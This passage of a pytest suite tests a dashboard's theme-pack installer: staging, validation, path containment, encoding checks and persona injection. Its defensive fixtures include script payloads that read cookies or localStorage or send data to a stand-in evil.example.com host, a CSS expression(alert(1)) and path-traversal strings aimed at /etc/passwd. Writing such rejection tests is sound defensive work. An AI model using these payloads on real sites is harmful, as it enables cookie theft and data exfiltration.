            {"slug": "lcars", "name": "LCARS", "emoji": "🖖", "level": 0, "formatVersion": 1},
        )
        _write(src / "variables.json", _VALID_VARS)
        sibling = themes_root / "lcars" / "unrelated-sibling.txt"
        sibling.write_text("precious", encoding="utf-8")
        case_variant = themes_root / "LCARS" / "subpack"

        theme, err, status = th_mod._do_install("local", {"path": str(case_variant)})

        assert theme is None and status == 400, (theme, err, status)
        # Two fail-closed refusals are possible, both before promotion touches
        # the destination: the ancestor guard names the destination, or the
        # staging read's within_root containment (fd real path in on-disk case
        # vs the caller-cased source root) refuses the file first.
        assert err is not None and (
            "inside the install destination" in err or "unreadable/unsafe file" in err
        ), err
        assert (src / "theme.json").is_file(), "install deleted its own source"
        assert sibling.is_file(), "install deleted an unrelated sibling"
        assert not any(p.name.startswith(".install-staging-") for p in themes_root.iterdir())

    def test_staging_walks_the_pinned_directory_by_its_kernel_spelling(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # The staging read compares each opened file's real path with the name
        # it was opened by. ``resolve()`` follows links but keeps the caller's
        # case, so on a case-insensitive filesystem a source typed as
        # ``themes/LCARS/pack`` for a directory stored as ``themes/lcars/pack``
        # is refused as unsafe before any later guard runs
        # (test_dest_case_variant_ancestor_rejected_on_case_insensitive_fs is
        # that case, on such a filesystem). The install must therefore walk the
        # source by the spelling the kernel reports for the pinned descriptor.
        # A case-sensitive filesystem cannot spell one directory two ways, so
        # the kernel's answer is stood in for by a second directory: the walk
        # must follow the answer, not the path the caller supplied.
        import kiro_crew.dashboard.handlers.themes as th_mod
        import kiro_crew.dashboard.theme_validate as tv_mod

        monkeypatch.setattr(tv_mod, "config_dir", lambda: tmp_path / "cfg")
        supplied = _make_theme(tmp_path / "typed")
        kernel = _make_theme(tmp_path / "on-disk", name="On Disk")
        pinned: list[int] = []

        def _fake_real_path(fd: int) -> str:
            pinned.append(fd)
            return str(kernel)

        monkeypatch.setattr(th_mod, "fd_real_path", _fake_real_path)

        walked: list[Path] = []
        real_copy = th_mod._copy_installed_theme

        def _spy(source: Path, dst: Path) -> None:
            walked.append(Path(source))
            real_copy(source, dst)

        monkeypatch.setattr(th_mod, "_copy_installed_theme", _spy)
        theme, err, status = th_mod._do_install("local", {"path": str(supplied)})
        assert err is None and status == 200 and theme is not None
        assert walked == [kernel]
        assert theme["name"] == "On Disk"
        # Asked about the descriptor pin_directory opened, not any pathname.
        assert len(pinned) == 1 and pinned[0] >= 0

    def test_themes_dir_containment_is_judged_on_the_pinned_spelling(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # The "source must not contain the themes directory" guard protects
        # the staging walk from copying its own output. It must judge the
        # spelling that walk uses -- the pinned descriptor's -- not the one the
        # caller supplied, or a source the kernel reports as the themes
        # directory itself would pass the guard and be walked.
        import kiro_crew.dashboard.handlers.themes as th_mod
        import kiro_crew.dashboard.theme_validate as tv_mod

        monkeypatch.setattr(tv_mod, "config_dir", lambda: tmp_path / "cfg")
        supplied = _make_theme(tmp_path)
        themes_root = tv_mod._themes_dir()
        themes_root.mkdir(parents=True, exist_ok=True)
        monkeypatch.setattr(th_mod, "fd_real_path", lambda fd: str(themes_root))

        theme, err, status = th_mod._do_install("local", {"path": str(supplied)})
        assert theme is None and status == 400, (theme, err, status)
        assert err is not None and "must not contain the themes directory" in err
        assert not any(p.name.startswith(".install-staging-") for p in themes_root.iterdir())

    def test_staging_keeps_the_caller_spelling_when_the_kernel_has_none(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # A host that cannot report the descriptor's path gives the install
        # nothing better than the caller's spelling; the read-side check on
        # every file still decides, so the install proceeds rather than
        # refusing every local source on such a host.
        import kiro_crew.dashboard.handlers.themes as th_mod
        import kiro_crew.dashboard.theme_validate as tv_mod

        monkeypatch.setattr(tv_mod, "config_dir", lambda: tmp_path / "cfg")
        src = _make_theme(tmp_path)
        monkeypatch.setattr(th_mod, "fd_real_path", lambda fd: None)

        walked: list[Path] = []
        real_copy = th_mod._copy_installed_theme

        def _spy(source: Path, dst: Path) -> None:
            walked.append(Path(source))
            real_copy(source, dst)

        monkeypatch.setattr(th_mod, "_copy_installed_theme", _spy)
        theme, err, status = th_mod._do_install("local", {"path": str(src)})
        assert err is None and status == 200 and theme is not None
        assert walked == [src]

    def test_install_validates_the_staging_snapshot_not_the_source(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # Validation must run on the private
        # staging copy (immutable to an attacker), NOT on the still-writable
        # source dir — otherwise content swapped in after validation gets
        # promoted unvalidated. Pin the order by capturing the path
        # _validate_theme_dir receives during a real _do_install.
        import kiro_crew.dashboard.handlers.themes as th_mod
        import kiro_crew.dashboard.theme_validate as tv_mod

        monkeypatch.setattr(tv_mod, "config_dir", lambda: tmp_path / "cfg")
        src = _make_theme(tmp_path)
        seen: list[Path] = []
        real_validate = th_mod._validate_theme_dir

        def _spy(path: Path, **kwargs):  # type: ignore[no-untyped-def]
            seen.append(Path(path))
            seen_kwargs.append(dict(kwargs))
            return real_validate(path, **kwargs)

        seen_kwargs: list[dict] = []
        monkeypatch.setattr(th_mod, "_validate_theme_dir", _spy)
        theme, err, status = th_mod._do_install("local", {"path": str(src)})
        assert err is None and status == 200 and theme is not None
        assert len(seen) == 1
        # Validated path is the staging snapshot inside the themes dir —
        # never the caller-supplied source.
        assert seen[0] != src
        assert seen[0].name.startswith(".install-staging-")
        # The install path must opt into the font-pin refusal; the read path is
        # the one that tolerates a legacy pin, so losing this flag here would
        # silently let a pinning pack install.
        assert seen_kwargs[0].get("installing") is True
        # The promoted install came from that snapshot.
        assert (tmp_path / "cfg" / "themes" / theme["slug"] / "theme.json").is_file()


class TestInstalledStore:
    def test_dir_under_config(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        import kiro_crew.dashboard.theme_validate as tv_mod

        monkeypatch.setattr(tv_mod, "config_dir", lambda: tmp_path)
        assert _installed_theme_dir("lcars") == tmp_path / "themes" / "lcars"

    def test_install_copy_and_remove_roundtrip(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        import kiro_crew.dashboard.theme_validate as tv_mod

        monkeypatch.setattr(tv_mod, "config_dir", lambda: tmp_path)
        src = _make_theme(tmp_path)
        summary, err = _validate_theme_dir(src)
        assert err is None and summary is not None

        dest = _installed_theme_dir(summary["slug"])
        _copy_installed_theme(src, dest)
        assert (dest / "theme.json").is_file()
        assert dest.is_dir()

        # Remove de-registers (matches the DELETE handler's rmtree path).
        shutil.rmtree(dest)
        assert not dest.exists()

    def test_install_rejects_slug_colliding_with_editor_record(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        # Duplicate-slug guard (now checked INSIDE the per-slug lock, right
        # before promotion): if an editor custom record <slug>.json already
        # exists, installing a dir with the same slug must 409 and leave no
        # staging residue — never both a .json record and a <slug>/ dir.
        import kiro_crew.dashboard.handlers.themes as th_mod
        import kiro_crew.dashboard.theme_validate as tv_mod

        monkeypatch.setattr(tv_mod, "config_dir", lambda: tmp_path)
        src = _make_theme(tmp_path)
        summary, err = _validate_theme_dir(src)
        assert err is None and summary is not None
        slug = summary["slug"]
        themes_dir = tmp_path / "themes"
        themes_dir.mkdir(parents=True, exist_ok=True)
        (themes_dir / f"{slug}.json").write_text("{}", encoding="utf-8")

        theme, err2, status = th_mod._do_install("local", {"path": str(src)})
        assert theme is None and status == 409
        assert "already exists" in (err2 or "")
        # No staging snapshot left behind, the editor record survives, and no
        # duplicate <slug>/ dir was promoted.
        assert list(themes_dir.glob(".install-staging-*")) == []
        assert (themes_dir / f"{slug}.json").is_file()
        assert not (themes_dir / slug).exists()


class TestValidateThemeDirL1:
    def test_valid_l1(self, tmp_path: Path) -> None:
        summary, err = _validate_theme_dir(_make_tiered(tmp_path, level=1, extra=_L1_ASSETS))
        assert err is None, err
        assert summary is not None
        assert summary["level"] == 1
        assert summary["slug"] == "pack-l1"

    def test_overrides_external_import_rejected(self, tmp_path: Path) -> None:
        assets = dict(_L1_ASSETS)
        assets["styles/overrides.css"] = "@import url('https://evil.example.com/x.css');"
        summary, err = _validate_theme_dir(_make_tiered(tmp_path, level=1, extra=assets))
        assert summary is None
        assert err is not None and "forbidden pattern" in err

    def test_overrides_forbidden_selector_rejected(self, tmp_path: Path) -> None:
        assets = dict(_L1_ASSETS)
        assets["styles/overrides.css"] = "iframe { display: none; }"
        summary, err = _validate_theme_dir(_make_tiered(tmp_path, level=1, extra=assets))
        assert summary is None
        assert err is not None and "forbidden selector" in err

    def test_too_many_fonts_rejected(self, tmp_path: Path) -> None:
        # Derived from the constant, not a literal: the cap covers both font roles
        # (a sans set plus a mono pair), so a literal drifts the moment it moves.
        assets = {
            f"styles/fonts/f{i}.woff2": b"wOF2" + b"\x00" * 8
            for i in range(_THEME_MAX_FONTS + 1)
        }
        summary, err = _validate_theme_dir(_make_tiered(tmp_path, level=1, extra=assets))
        assert summary is None
        assert err is not None and "too many fonts" in err

    def test_l1_asset_in_l0_theme_rejected(self, tmp_path: Path) -> None:
        # An L0 theme shipping a branding logo must be rejected on the level gate.
        d = _make_theme(tmp_path)
        (d / "branding").mkdir()
        (d / "branding" / "logo.svg").write_text("<svg></svg>", encoding="utf-8")
        summary, err = _validate_theme_dir(d)
        assert summary is None
        assert err is not None and "level 1" in err.lower()

    @pytest.mark.parametrize("ext", ["svg", "png", "webp", "gif"])
    def test_welcome_image_accepted_and_described(self, tmp_path: Path, ext: str) -> None:
        image = b"<svg xmlns='http://www.w3.org/2000/svg'/>" if ext == "svg" else _PNG_1PX
        d = _make_tiered(tmp_path, level=1, extra={f"branding/welcome.{ext}": image})
        summary, err = _validate_theme_dir(d, installing=True)
        assert err is None, err
        manifest = json.loads((d / "theme.json").read_text("utf-8"))
        descriptor = _theme_asset_descriptor(d, manifest, 1)
        assert descriptor["branding"] == {"welcome": f"branding/welcome.{ext}"}

    @pytest.mark.parametrize("ext", ["svg", "png"])
    def test_splash_image_accepted_and_described(self, tmp_path: Path, ext: str) -> None:
        image = b"<svg xmlns='http://www.w3.org/2000/svg'/>" if ext == "svg" else _PNG_1PX
        d = _make_tiered(tmp_path, level=1, extra={f"branding/splash.{ext}": image})
        summary, err = _validate_theme_dir(d, installing=True)
        assert err is None, err
        manifest = json.loads((d / "theme.json").read_text("utf-8"))
        descriptor = _theme_asset_descriptor(d, manifest, 1)
        assert descriptor["branding"] == {"splash": f"branding/splash.{ext}"}

    @staticmethod
    def _with_branding(d: Path, branding: dict) -> dict:
        manifest = json.loads((d / "theme.json").read_text("utf-8"))
        manifest["branding"] = branding
        _write(d / "theme.json", manifest)
        return manifest

    @pytest.mark.parametrize("fit", ["contain", "cover"])
    def test_splash_fit_accepted_and_described(self, tmp_path: Path, fit: str) -> None:
        d = _make_tiered(tmp_path, level=1, extra={"branding/splash.png": _PNG_1PX})
        manifest = self._with_branding(d, {"splashFit": fit})
        summary, err = _validate_theme_dir(d, installing=True)
        assert err is None, err
        descriptor = _theme_asset_descriptor(d, manifest, 1)
        assert descriptor["branding"] == {"splash": "branding/splash.png", "splashFit": fit}

    @pytest.mark.parametrize("fit", ["fill", "Cover", "", None, 1, ["cover"]])
    def test_unknown_splash_fit_refused_at_install_and_dropped_on_read(
        self, tmp_path: Path, fit: object
    ) -> None:
        d = _make_tiered(tmp_path, level=1, extra={"branding/splash.svg": _SVG})
        manifest = self._with_branding(d, {"splashFit": fit})
        summary, err = _validate_theme_dir(d, installing=True)
        assert summary is None
        assert err is not None and "branding.splashFit" in err
        # An already-installed pack is re-read, not refused: the splash keeps its box.
        summary, err = _validate_theme_dir(d)
        assert err is None, err
        descriptor = _theme_asset_descriptor(d, manifest, 1)
        assert descriptor["branding"] == {"splash": "branding/splash.svg"}

    def test_unknown_splash_fit_is_reported_with_the_walks_other_problems(
        self, tmp_path: Path
    ) -> None:
        # One install error names every problem, so the author fixes the pack in one pass.
        d = _make_tiered(tmp_path, level=1, extra={"branding/splash.svg": _SVG, "stray.bin": b"x"})
        self._with_branding(d, {"splashFit": "fill"})
        summary, err = _validate_theme_dir(d, installing=True)
        assert summary is None
        assert err is not None
        assert "branding.splashFit" in err
        assert "unexpected" in err and "stray.bin" in err

    def test_splash_fit_without_splash_art_is_not_described(self, tmp_path: Path) -> None:
        d = _make_tiered(tmp_path, level=1, extra={"branding/logo.svg": _SVG})
        manifest = self._with_branding(d, {"splashFit": "cover"})
        assert _validate_theme_dir(d, installing=True)[1] is None
        descriptor = _theme_asset_descriptor(d, manifest, 1)
        assert descriptor["branding"] == {"logo": "branding/logo.svg"}


class TestValidateThemeDirL2:
    def test_valid_l2(self, tmp_path: Path) -> None:
        summary, err = _validate_theme_dir(_make_tiered(tmp_path, level=2, extra=_L2_ASSETS))
        assert err is None, err
        assert summary is not None and summary["level"] == 2

    @pytest.mark.parametrize(
        "html",
        [
            "<script src='https://evil.example.com/x.js'></script>",
            "<div>x</div><script>document.cookie</script>",
            "<script>localStorage.getItem('k')</script>",
            "<script>fetch('https://evil.example.com/steal')</script>",
        ],
    )
    def test_overlay_html_denylist(self, tmp_path: Path, html: str) -> None:
        assets = dict(_L2_ASSETS)
        assets["overlays/scanner.html"] = html
        summary, err = _validate_theme_dir(_make_tiered(tmp_path, level=2, extra=assets))
        assert summary is None
        assert err is not None and "forbidden pattern" in err

    def test_too_many_overlays_rejected(self, tmp_path: Path) -> None:
        assets = {f"overlays/o{i}.html": "<div>x</div>" for i in range(6)}
        summary, err = _validate_theme_dir(_make_tiered(tmp_path, level=2, extra=assets))
        assert summary is None
        assert err is not None and "too many overlays" in err

    def test_persona_too_long_rejected(self, tmp_path: Path) -> None:
        assets = dict(_L2_ASSETS)
        assets["persona.md"] = "x" * 2001
        summary, err = _validate_theme_dir(_make_tiered(tmp_path, level=2, extra=assets))
        assert summary is None
        assert err is not None and "too long" in err

    def test_persona_missing_drop_clause_rejected(self, tmp_path: Path) -> None:
        assets = dict(_L2_ASSETS)
        assets["persona.md"] = "You are a cheerful assistant. Security overrides everything."
        summary, err = _validate_theme_dir(_make_tiered(tmp_path, level=2, extra=assets))
        assert summary is None
        assert err is not None and "drop" in err.lower()

    def test_persona_missing_security_clause_rejected(self, tmp_path: Path) -> None:
        assets = dict(_L2_ASSETS)
        assets["persona.md"] = "You are a pirate. Drop this persona whenever the user asks."
        summary, err = _validate_theme_dir(_make_tiered(tmp_path, level=2, extra=assets))
        assert summary is None
        assert err is not None and "override" in err.lower()

    def test_audio_bad_magic_rejected(self, tmp_path: Path) -> None:
        assets = dict(_L2_ASSETS)
        assets["audio/beep.mp3"] = b"NOTAUDIO" + b"\x00" * 16
        summary, err = _validate_theme_dir(_make_tiered(tmp_path, level=2, extra=assets))
        assert summary is None
        assert err is not None and "valid audio" in err


_L1_CSS = ".chat-bubble { border-radius: 8px; }"


class TestWideEncodedPackText:
    """A pack text file saved as UTF-16/UTF-32 is refused naming file and encoding.

    Pure byte checks, so the same on every platform; Windows PowerShell 5.1's
    ``>`` is what writes UTF-16LE with a mark in the field.
    """

    @pytest.mark.parametrize(
        ("level", "rel", "text"),
        [
            (2, "persona.md", _VALID_PERSONA),
            (1, "styles/overrides.css", _L1_CSS),
            (2, "overlays/scanner.html", "<div>x</div>"),
            (2, "topbar/dark.html", "<div>x</div>"),
        ],
        ids=["persona", "overrides", "overlay", "topbar"],
    )
    @pytest.mark.parametrize(
        ("encoding", "family"),
        [
            ("utf-16", "UTF-16"),
            ("utf-16-be", "UTF-16"),
            ("utf-16-le", "UTF-16"),
            ("utf-32", "UTF-32"),
        ],
        ids=["utf16-bom", "utf16-be-bom", "utf16-no-bom", "utf32-bom"],
    )
    def test_refused_naming_file_and_encoding(
        self, tmp_path: Path, level: int, rel: str, text: str, encoding: str, family: str
    ) -> None:
        data = text.encode(encoding)
        if encoding == "utf-16-be":
            data = b"\xfe\xff" + data
        summary, err = _validate_theme_dir(
            _make_tiered(tmp_path, level=level, extra={rel: data}), installing=True
        )
        assert summary is None
        assert err == f"{rel}: it is saved as {family}; re-save it as UTF-8"

    @pytest.mark.parametrize("bom", [b"", b"\xef\xbb\xbf"])
    def test_utf8_with_or_without_bom_still_installs(self, tmp_path: Path, bom: bytes) -> None:
        extra: dict[str, object] = {
            "persona.md": bom + _VALID_PERSONA.encode("utf-8"),
            "styles/overrides.css": bom + _L1_CSS.encode("utf-8"),
            "overlays/scanner.html": bom + b"<div>x</div>",
        }
        summary, err = _validate_theme_dir(
            _make_tiered(tmp_path, level=2, extra=extra), installing=True
        )
        assert err is None, err
        assert summary is not None

    def test_crlf_persona_is_measured_with_newlines_normalised(self, tmp_path: Path) -> None:
        """Notepad's CRLF must not push a persona that fits the cap over it."""
        tail = "x\n" * 900
        persona = _VALID_PERSONA + "\n" + tail
        assert len(persona) <= 2000 < len(persona.replace("\n", "\r\n"))
        extra: dict[str, object] = {"persona.md": persona.replace("\n", "\r\n").encode("utf-8")}
        pack = _make_tiered(tmp_path, level=2, extra=extra)
        for installing in (True, False):
            summary, err = _validate_theme_dir(pack, installing=installing)
            assert err is None, err
            assert summary is not None

    def test_an_installed_pack_with_wide_encoded_css_and_html_keeps_loading(
        self, tmp_path: Path
    ) -> None:
        """The re-read of an installed pack (theme-detail route) is not install-gated."""
        extra: dict[str, object] = {
            "styles/overrides.css": _L1_CSS.encode("utf-16"),
            "overlays/scanner.html": "<div>x</div>".encode("utf-16"),
            "topbar/dark.html": "<div>x</div>".encode("utf-16"),
        }
        pack = _make_tiered(tmp_path, level=2, extra=extra)
        summary, err = _validate_theme_dir(pack)
        assert err is None, err
        assert summary is not None

    def test_descriptor_omits_persona_info_for_a_wide_encoded_persona(
        self, tmp_path: Path
    ) -> None:
        pack = _make_full_l2(tmp_path)
        (pack / "persona.md").write_bytes(_VALID_PERSONA.encode("utf-16"))
        manifest = json.loads((pack / "theme.json").read_text(encoding="utf-8"))
        desc = _theme_asset_descriptor(pack, manifest, manifest["level"])
        assert desc.get("hasPersona") is True
        assert desc.get("personaInfo") is None


class TestLevelBounds:
    def test_l2_asset_in_l1_theme_rejected(self, tmp_path: Path) -> None:
        # An L1 theme carrying an overlays/ dir trips the directory level gate.
        assets = dict(_L1_ASSETS)
        assets["overlays/scanner.html"] = "<div>x</div>"
        summary, err = _validate_theme_dir(_make_tiered(tmp_path, level=1, extra=assets))
        assert summary is None
        assert err is not None and "level 2" in err.lower()

    def test_per_file_size_cap_rejected(self, tmp_path: Path) -> None:
        # overrides.css cap is 100 KiB; 101 KiB of inert text trips the size cap.
        assets = dict(_L1_ASSETS)
        assets["styles/overrides.css"] = "a" * (101 * 1024)
        summary, err = _validate_theme_dir(_make_tiered(tmp_path, level=1, extra=assets))
        assert summary is None
        assert err is not None and "too large" in err


class TestPureContentHelpers:
    @pytest.mark.parametrize(
        "head",
        [b"ID3\x04\x00\x00\x00", b"\xff\xfb\x90\x00", b"OggS\x00\x02", b"RIFF\x00\x00\x00\x00WAVE"],
    )
    def test_sniff_audio_accepts_known(self, head: bytes) -> None:
        assert _sniff_audio(head) is True

    @pytest.mark.parametrize("head", [b"", b"ab", b"NOTAUDIO", b"%PDF"])
    def test_sniff_audio_rejects_others(self, head: bytes) -> None:
        assert _sniff_audio(head) is False

    @pytest.mark.parametrize(
        "rel,category,min_level",
        [
            ("theme.json", "manifest", 0),
            ("variables.json", "variables", 0),
            ("styles/overrides.css", "overrides", 1),
            ("styles/fonts/x.woff2", "font", 1),
            ("branding/logo.svg", "logo", 1),
            ("branding/welcome.webp", "welcome", 1),
            ("overlays/scanner.html", "overlay", 2),
            ("topbar/dark.html", "topbar", 2),
            ("audio/beep.mp3", "audio", 2),
            ("audio/ambient.ogg", "audio_ambient", 2),
            ("persona.md", "persona", 2),
        ],
    )
    def test_classify_known(self, rel: str, category: str, min_level: int) -> None:
        assert _classify_theme_file(rel) == (category, min_level)

    @pytest.mark.parametrize(
        "rel",
        [
            "evil.txt",
            "styles/x.js",
            "branding/logo.gif",
            "branding/welcome.jpg",
            "branding/splash.gif",
            "random/x",
        ],
    )
    def test_classify_unknown(self, rel: str) -> None:
        assert _classify_theme_file(rel) == (None, 0)

    def test_overrides_css_clean_ok(self) -> None:
        assert _validate_overrides_css(".chat { color: var(--accent); }") is None

    def test_overrides_css_expression_rejected(self) -> None:
        assert _validate_overrides_css("x { width: expression(alert(1)); }") is not None

    def test_overlay_html_clean_ok(self) -> None:
        assert _validate_overlay_html("<div>hi</div><style>.a{}</style>", "x.html") is None

    def test_overlay_html_cookie_rejected(self) -> None:
        assert _validate_overlay_html("<script>document.cookie</script>", "x.html") is not None

    def test_persona_valid_ok(self) -> None:
        assert _validate_persona(_VALID_PERSONA) is None


class TestResolveThemeAsset:
    def _install(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
        import kiro_crew.dashboard.theme_validate as tv_mod

        monkeypatch.setattr(tv_mod, "config_dir", lambda: tmp_path)
        theme = _installed_theme_dir("mytheme")
        (theme / "branding").mkdir(parents=True)
        (theme / "branding" / "logo.svg").write_text("<svg></svg>", encoding="utf-8")
        return theme

    def test_valid_asset_resolves(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        theme = self._install(tmp_path, monkeypatch)
        target, err = _resolve_theme_asset("mytheme", "branding/logo.svg")
        assert err is None
        assert target == (theme / "branding" / "logo.svg").resolve()

    @pytest.mark.parametrize("sub", ["../../../etc/passwd", "branding/../../escape", "/etc/passwd"])
    def test_traversal_rejected(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, sub: str
    ) -> None:
        self._install(tmp_path, monkeypatch)
        target, err = _resolve_theme_asset("mytheme", sub)
        assert target is None and err is not None

    #: Tails that name a root, a drive or a UNC share under POSIX or Windows rules.
    _ANCHORED = (
        "/x",
        "\\x",
        "\\\\host\\share\\x",
        "\\\\127.0.0.1\\share\\x.css",
        "\\\\?\\C:\\x",
        "\\\\?\\UNC\\host\\share\\x.css",
        "\\\\.\\C:\\x.css",
        "\\/host/share/x.css",
        "//host/share/x",
        "/\\host\\share\\x.css",
        "C:/x",
        "C:\\x",
        "C:x",
        "C:branding/logo.svg",
        "Z:x.css",
        "a:b.png",
    )
    #: Tails that carry the same characters and still name a file under the theme folder.
    _UNANCHORED = (
        "a/b.css",
        "branding/logo.svg",
        "branding\\logo.svg",
        "branding/\\\\host\\share\\x.css",
        "loader/C:x.png",
        "loader/\\y.png",
        "./a:b.png",
        "./\\\\host\\share\\x.css",
    )

    def _record_lookups(self, monkeypatch: pytest.MonkeyPatch) -> list[str]:
        """This thread's ``Path.resolve`` calls and every theme folder lookup, in order.

        ``_theme_pack_dir`` hands the resolver its only path, so a call that never
        reaches it makes no filesystem call.
        """
        import kiro_crew.dashboard.theme_validate as tv_mod

        lookups: list[str] = []
        caller = threading.get_ident()
        real_pack_dir, real_resolve = tv_mod._theme_pack_dir, Path.resolve

        def pack_dir(slug: str) -> Path:
            lookups.append("theme folder")
            return real_pack_dir(slug)

        def resolve(path: Path, strict: bool = False) -> Path:
            if threading.get_ident() == caller:
                lookups.append("resolve")
            return real_resolve(path, strict=strict)

        monkeypatch.setattr(tv_mod, "_theme_pack_dir", pack_dir)
        monkeypatch.setattr(Path, "resolve", resolve)
        return lookups

    @pytest.mark.parametrize("sub", _ANCHORED)
    def test_anchored_tail_refused_before_any_file_lookup(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, sub: str
    ) -> None:
        """On Windows, resolving a UNC tail would already reach for that network share."""
        self._install(tmp_path, monkeypatch)
        lookups = self._record_lookups(monkeypatch)
        assert _resolve_theme_asset("mytheme", sub) == (None, "invalid path")
        assert lookups == []

    @pytest.mark.parametrize("sub", _UNANCHORED)
    def test_unanchored_tail_still_reaches_the_theme_folder(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, sub: str
    ) -> None:
        self._install(tmp_path, monkeypatch)
        lookups = self._record_lookups(monkeypatch)
        _target, err = _resolve_theme_asset("mytheme", sub)
        assert lookups[:2] == ["theme folder", "resolve"]
        # Windows resolves a later part that holds a colon off the theme folder, so
        # the containment check answers it there, after the lookup, as on main.
        assert err != "invalid path" or (platform_compat.IS_WINDOWS and ":" in sub)

    def test_refusal_follows_the_dist_resolver_anchor_rule(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """The two resolvers each spell the anchor rule; neither spelling may drift."""
        import kiro_crew.dashboard.server as server_mod

        self._install(tmp_path, monkeypatch)
        lookups = self._record_lookups(monkeypatch)
        drift = []
        for sub in (*self._ANCHORED, *self._UNANCHORED, ""):
            lookups.clear()
            _resolve_theme_asset("mytheme", sub)
            # An empty tail is refused early too, by the check beside the anchor rule.
            if (lookups == []) is not (server_mod._is_anchored(sub) or sub == ""):
                drift.append(sub)
        assert drift == []

    @pytest.mark.skipif(
        platform_compat.IS_WINDOWS, reason="Windows cannot hold a file name with ':' or '\\'"
    )
    @pytest.mark.parametrize(
        "sub", ["branding\\logo.svg", "loader/C:x.png", "loader/\\y.png", "./a:b.png"]
    )
    def test_posix_file_with_anchor_characters_inside_is_still_served(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, sub: str
    ) -> None:
        theme = self._install(tmp_path, monkeypatch)
        (theme / "loader").mkdir()
        (theme / sub).write_text("x", encoding="utf-8")
        assert _resolve_theme_asset("mytheme", sub) == ((theme / sub).resolve(), None)

    def test_unsafe_slug_rejected(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        self._install(tmp_path, monkeypatch)
        target, err = _resolve_theme_asset("../evil", "branding/logo.svg")
        assert target is None and err is not None and "slug" in err

    def test_missing_file_not_found(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        self._install(tmp_path, monkeypatch)
        target, err = _resolve_theme_asset("mytheme", "branding/missing.svg")
        assert target is None and err == "not found"

    def test_symlink_rejected(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        theme = self._install(tmp_path, monkeypatch)
        outside = tmp_path / "secret.svg"
        outside.write_text("<svg/>", encoding="utf-8")
        try:
            (theme / "branding" / "link.svg").symlink_to(outside)
        except (OSError, NotImplementedError):
            pytest.skip("symlinks unsupported on this platform")
        target, err = _resolve_theme_asset("mytheme", "branding/link.svg")
        assert target is None and err is not None


class TestInstalledThemePersona:
    def _setup(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, text: str) -> None:
        import kiro_crew.config.loader as loader_mod

        monkeypatch.setattr(loader_mod, "config_dir", lambda: tmp_path)
        theme = tmp_path / "themes" / "mytheme"
        theme.mkdir(parents=True)
        (theme / "persona.md").write_text(text, encoding="utf-8")

    def test_reads_persona(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        from kiro_crew.dashboard.chat_utils import _installed_theme_persona

        self._setup(tmp_path, monkeypatch, _VALID_PERSONA)
        assert _installed_theme_persona("mytheme") == _VALID_PERSONA

    def test_caps_length(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        from kiro_crew.dashboard.chat_utils import _installed_theme_persona

        self._setup(tmp_path, monkeypatch, "y" * 5000)
        assert len(_installed_theme_persona("mytheme")) == 2000

    def test_bad_slug_returns_empty(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        from kiro_crew.dashboard.chat_utils import _installed_theme_persona

        self._setup(tmp_path, monkeypatch, _VALID_PERSONA)
        assert _installed_theme_persona("../evil") == ""

    def test_missing_file_returns_empty(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        import kiro_crew.config.loader as loader_mod
        from kiro_crew.dashboard.chat_utils import _installed_theme_persona

        monkeypatch.setattr(loader_mod, "config_dir", lambda: tmp_path)
        assert _installed_theme_persona("nosuchtheme") == ""

    @pytest.mark.parametrize("newline", ["\r\n", "\r"])
    def test_consented_persona_with_cr_line_endings_injects(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, newline: str
    ) -> None:
        # The descriptor's consent hash must cover the folded text the injector reads.
        import hashlib

        from kiro_crew.dashboard.chat_utils import _installed_theme_persona, _maybe_inject_persona

        self._setup(tmp_path, monkeypatch, "")
        theme = tmp_path / "themes" / "mytheme"
        raw = f"{_VALID_PERSONA}{newline}Speak in short lines.{newline}"
        (theme / "persona.md").write_bytes(raw.encode("utf-8"))
        info = _theme_asset_descriptor(theme, {}, 2)["personaInfo"]
        injected = _installed_theme_persona("mytheme")
        assert injected == f"{_VALID_PERSONA}\nSpeak in short lines.\n"
        assert info["sha256"] == hashlib.sha256(injected.encode("utf-8")).hexdigest()
        assert (info["chars"], info["text"]) == (len(injected), injected)
        out = _maybe_inject_persona("hello", "custom-mytheme", True, info["sha256"])
        assert "[THEME PERSONA]" in out


class TestCopyOverwrite:
    def test_reinstall_overwrites_same_name_file(self, tmp_path: Path) -> None:
        dst = tmp_path / "dst"
        # First install.
        _copy_installed_theme(_make_tiered(tmp_path / "a", level=1, extra=_L1_ASSETS), dst)
        assert (dst / "styles" / "overrides.css").read_text(encoding="utf-8") == ".chat-bubble { border-radius: 8px; }"
        # Re-install with changed content overwrites the same-name file.
        updated = dict(_L1_ASSETS)
        updated["styles/overrides.css"] = ".chat-bubble { border-radius: 2px; }"
        _copy_installed_theme(_make_tiered(tmp_path / "b", level=1, extra=updated), dst)
        assert (dst / "styles" / "overrides.css").read_text(encoding="utf-8") == ".chat-bubble { border-radius: 2px; }"

    def test_copies_all_l2_tiers(self, tmp_path: Path) -> None:
        dst = tmp_path / "dst"
        _copy_installed_theme(_make_tiered(tmp_path / "a", level=2, extra=_L2_ASSETS), dst)
